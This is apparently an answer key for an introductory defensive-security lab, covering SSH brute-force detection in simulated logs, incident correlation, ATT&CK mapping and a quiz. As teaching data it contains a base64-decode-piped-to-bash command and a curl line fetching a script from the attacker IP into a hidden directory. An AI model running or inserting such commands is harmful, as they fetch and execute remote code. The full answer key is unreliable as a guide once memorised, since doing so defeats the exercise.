# Answers: Introduction to Defensive Cybersecurity Skills

Course: SEC-100 (Cybersecurity Essentials) · Module 23 · Level 100

Worked solutions to `lab/`. Try each exercise yourself before reading. All commands assume you are in the
`lab/` directory and have run `python3 -I generate_telemetry.py`. (If you use the container,
`docker compose run --rm analyst` first, then run the same commands inside it.)

**Ground-truth summary (what a completed `findings.txt` contains):**

```
attacker_ip            = 203.0.113.66
failed_count           = 12
compromised_user       = svc_backup
attack_id_bruteforce   = T1110        (sub-technique T1110.001 Password Guessing also accepted)
attack_id_validaccounts= T1078
decoded_marker         = SEC100{enc0ded_payl0ad_sp0tted}
attack_id_obfuscation  = T1027
attack_id_ingress      = T1105
```

---

## Exercise 1 — Generate the telemetry

```bash
python3 -I generate_telemetry.py
```

Output reports the two files and their sizes:

```
  .../data/auth.log  (25 lines)
  .../data/process_events.jsonl  (15 events)
```

Confirm they exist:

```bash
ls -l data/
wc -l data/auth.log data/process_events.jsonl
#   25 data/auth.log
#   15 data/process_events.jsonl
```

**Why this first.** A defender never practises detection on data whose "ground truth" is unknown — you
could not tell a true positive from a false one. Generating deterministic telemetry (here) or running
benign, ATT&CK-mapped tests (Atomic Red Team, in production) gives you a known answer to validate
detections against. **Success:** both files exist; counts are 25 and 15.

## Exercise 2 — Detect the brute-force burst

Pull the source IP out of every failed-login line and rank them:

```bash
grep "Failed password" data/auth.log \
  | grep -oE "from [0-9.]+" | awk '{print $2}' \
  | sort | uniq -c | sort -rn
```

Output:

```
  12 203.0.113.66
   1 10.0.0.52
   1 10.0.0.41
```

`203.0.113.66` stands out with **12** failures versus one-offs from internal IPs (a user mistyping once).
That is the attacker. The two single failures (`10.0.0.52`, `10.0.0.41`) are the benign noise the exercise
warned about — **do not** count them, which is why a naive `grep -c "Failed password"` (→ 14) is wrong.

A pure-Python equivalent, if `awk` is unavailable:

```bash
python3 -I -c "import re,collections; \
c=collections.Counter(re.search(r'from (\d+\.\d+\.\d+\.\d+)',l).group(1) \
for l in open('data/auth.log') if 'Failed password' in l); print(c.most_common())"
```

**Record:** `attacker_ip = 203.0.113.66`, `failed_count = 12`.

**Dead end worth knowing:** counting *all* failed logins, or counting distinct usernames, both give
misleading numbers. The signal is *failures grouped by source IP*.

## Exercise 3 — Find the success after the burst

```bash
grep "Accepted password" data/auth.log | grep 203.0.113.66
```

```
Dec 16 09:15:30 workstation01 sshd[2044]: Accepted password for svc_backup from 203.0.113.66 port 51044 ssh2
```

After 12 failures the attacker guessed `svc_backup`'s password and got in. This single line is the whole
ball game: a *successful* login from an IP that was just brute-forcing you is a near-certain compromise.
Note `svc_backup` is a **service account** — those often have weak, rarely-rotated passwords and should
never be reachable over password SSH.

**Record:** `compromised_user = svc_backup`.

## Exercise 4 — Spot and decode the anomalous command

Find the encoded command line in the process log:

```bash
grep -i base64 data/process_events.jsonl
```

```json
{"ts": "2026-12-16T09:15:36", ... "user": "svc_backup", "pid": 2061, "ppid": 2045,
 "process": "bash", "cmdline": "bash -c echo U0VDMTAwe2VuYzBkZWRfcGF5bDBhZF9zcDB0dGVkfQ== | base64 -d | bash"}
```

The user is `svc_backup` — the account just compromised in Exercise 3. Decode the blob:

```bash
echo 'U0VDMTAwe2VuYzBkZWRfcGF5bDBhZF9zcDB0dGVkfQ==' | base64 -d; echo
# SEC100{enc0ded_payl0ad_sp0tted}
```

Or extract-and-decode in one go, and the fully Python route:

```bash
grep -i base64 data/process_events.jsonl | grep -oE "[A-Za-z0-9+/=]{20,}" | base64 -d; echo

python3 -I -c "import base64; print(base64.b64decode('U0VDMTAwe2VuYzBkZWRfcGF5bDBhZF9zcDB0dGVkfQ==').decode())"
```

**Why it matters.** The command was base64-encoded specifically so a casual glance (or a naive
string-match rule) would miss it. The *presence* of `echo <blob> | base64 -d | bash` is itself the
detection — decoding simply confirms intent.

**Record:** `decoded_marker = SEC100{enc0ded_payl0ad_sp0tted}`.

## Exercise 5 — Spot the suspicious download

```bash
jq -r 'select(.cmdline | test("curl|wget")) | .cmdline' data/process_events.jsonl
# or, without jq:
grep -E "curl|wget" data/process_events.jsonl
```

```
curl -s http://203.0.113.66/u.sh -o /tmp/.cache/.u.sh
```

Three tells: a trusted binary (`curl`) is **fetching from the attacker IP** (`203.0.113.66` — the same
host that brute-forced in), the target directory is **hidden** (`/tmp/.cache/.u.sh`, a dot-directory and
dot-file), and it is `svc_backup` running it moments after login. This is next-stage tooling being pulled
onto the host. (Remember: no network call actually happened — this is simulated log data.)

**Note the correlation:** attacker IP in Exercise 2 = source of the success in Exercise 3 = account in
Exercise 4 = downloader here. One coherent intrusion.

## Exercise 6 — Capstone: correlate and map to ATT&CK

Assign a technique ID to each behaviour (IDs from <https://attack.mitre.org/>):

| Behaviour (evidence) | ATT&CK technique | ID |
|---|---|---|
| 12 failed SSH logins from one IP (Ex. 2) | Brute Force → Password Guessing | **T1110** (.001) |
| Success with the guessed service-account credential (Ex. 3) | Valid Accounts | **T1078** |
| `echo <base64> \| base64 -d \| bash` (Ex. 4) | Obfuscated Files or Information | **T1027** |
| ...and it is executed through a Unix shell (Ex. 4) | Command and Scripting Interpreter → Unix Shell | T1059(.004) |
| `curl http://203.0.113.66/... -o /tmp/.cache/...` (Ex. 5) | Ingress Tool Transfer | **T1105** |

The one-paragraph incident narrative a SOC analyst would write:

> An external host (`203.0.113.66`) conducted an SSH **password-guessing** attack (**T1110.001**),
> producing 12 failed logins before succeeding against the `svc_backup` service account. The attacker then
> authenticated with those now-**valid credentials** (**T1078**) and, as `svc_backup`, executed a
> **base64-obfuscated** command (**T1027**) via the **Unix shell** (**T1059.004**) and used `curl` to
> **transfer a second-stage tool** (**T1105**) from the same host into a hidden directory. The brute-forced
> account and the account running the post-access commands are identical, confirming a single intrusion.

Fill `findings.txt` and grade:

```bash
cp findings.template.txt findings.txt   # if you haven't already
# edit findings.txt with the eight values from the ground-truth summary above
python3 -I check.py
```

Expected:

```
8/8 checks passed
All correct. You generated telemetry, detected the activity, and mapped it to ATT&CK.
```

The checker accepts either the base technique (`T1110`) or a sub-technique (`T1110.001`) for the ATT&CK
fields, and is case-insensitive.

---

## Self-check quiz

1. **What is the difference between the red team and the blue team, and what does a "purple team" add?**

2. **Explain "defence-in-depth" and "assume breach" in one sentence each. Why do they push a SOC to invest
   in detection and response, not just prevention?**

3. **A SOC runs in tiers. What does a Tier 1 analyst mainly do, and how does that differ from Tier 3?**

4. **Name the three monitoring technologies by acronym (central log engine; endpoint agent; network
   sensor) and say what each watches.**

5. **In the lab, why is `grep -c "Failed password"` (which returns 14) the *wrong* way to size the
   brute-force attack, and what is the right grouping?**

6. **Why is a single "Accepted password" line more important to the investigation than all twelve "Failed
   password" lines?**

7. **The attacker base64-encoded their command. According to the Pyramid of Pain, why is detecting the
   *behaviour* (`... | base64 -d | bash`) more valuable than blocklisting the attacker's IP?**

8. **Put these NIST SP 800-61 phases in order and say where "lessons learned" lives: Containment/
   Eradication/Recovery, Detection & Analysis, Post-Incident Activity, Preparation.**

9. **Give the ATT&CK ID for Brute Force and for Ingress Tool Transfer.**

10. **State the "attacker-informed defence" loop in four steps (the one you performed in this lab).**

### Answers

1. **Red** emulates adversaries (offence); **blue** defends (builds controls, monitors, responds). A
   **purple team** is the practice of red and blue sharing knowledge so every demonstrated attack becomes
   a built detection — collaboration, not a separate team.

2. **Defence-in-depth:** layer independent controls so that when one fails another still catches the
   attacker. **Assume breach:** operate as though an attacker is already inside. Both accept that
   prevention eventually fails, so fast **detection and response** are as important as walls — the SOC's
   whole reason to exist.

3. **Tier 1** triages the alert queue: first-pass investigation, close false positives, escalate real
   ones (high volume, fast). **Tier 3** proactively **threat-hunts**, reverse-engineers malware, and
   **builds new detections** — the advanced end that feeds improvements back down.

4. **SIEM** — central log aggregation/correlation and alerting; **EDR** — endpoint agent recording
   process/file/network behaviour (and able to block/isolate); **IDS/IPS** — network sensor inspecting
   traffic (IDS alerts, IPS can block inline).

5. `grep -c` counts **all** failed logins (12 attacker + 2 benign internal = 14), mixing noise with the
   attack. The right approach groups failures **by source IP** (`... | uniq -c`), which isolates the
   attacker's **12** and ignores one-off user typos.

6. Twelve failures only show *attempts*; the single **success from the same attacker IP** shows the
   attack **worked** — it marks the actual compromise and the account (`svc_backup`) the attacker now
   controls. "Did it work?" is the question that turns noise into an incident.

7. An **IP address** sits near the bottom of the Pyramid of Pain — the attacker rotates it in seconds, so
   a blocklist buys almost nothing. The **TTP/behaviour** (encode-then-pipe-to-shell) is near the top:
   changing it forces the attacker to re-tool, so a behaviour detection keeps working across campaigns.

8. **Preparation → Detection & Analysis → Containment, Eradication & Recovery → Post-Incident Activity.**
   "Lessons learned" is the Post-Incident Activity phase, and it **loops back into Preparation** (new
   detections and hardening for next time). (SANS calls the model PICERL.)

9. **Brute Force = T1110** (Password Guessing = T1110.001); **Ingress Tool Transfer = T1105**.

10. **Generate** benign attack-like telemetry → **write a detection** that finds it → **recover the
    evidence/marker** that proves the finding → **map it to a MITRE ATT&CK technique** (so coverage can be
    measured and the finding communicated). Because you can produce an attack's footprint, you can build
    the detection for it — attacker-informed defence.
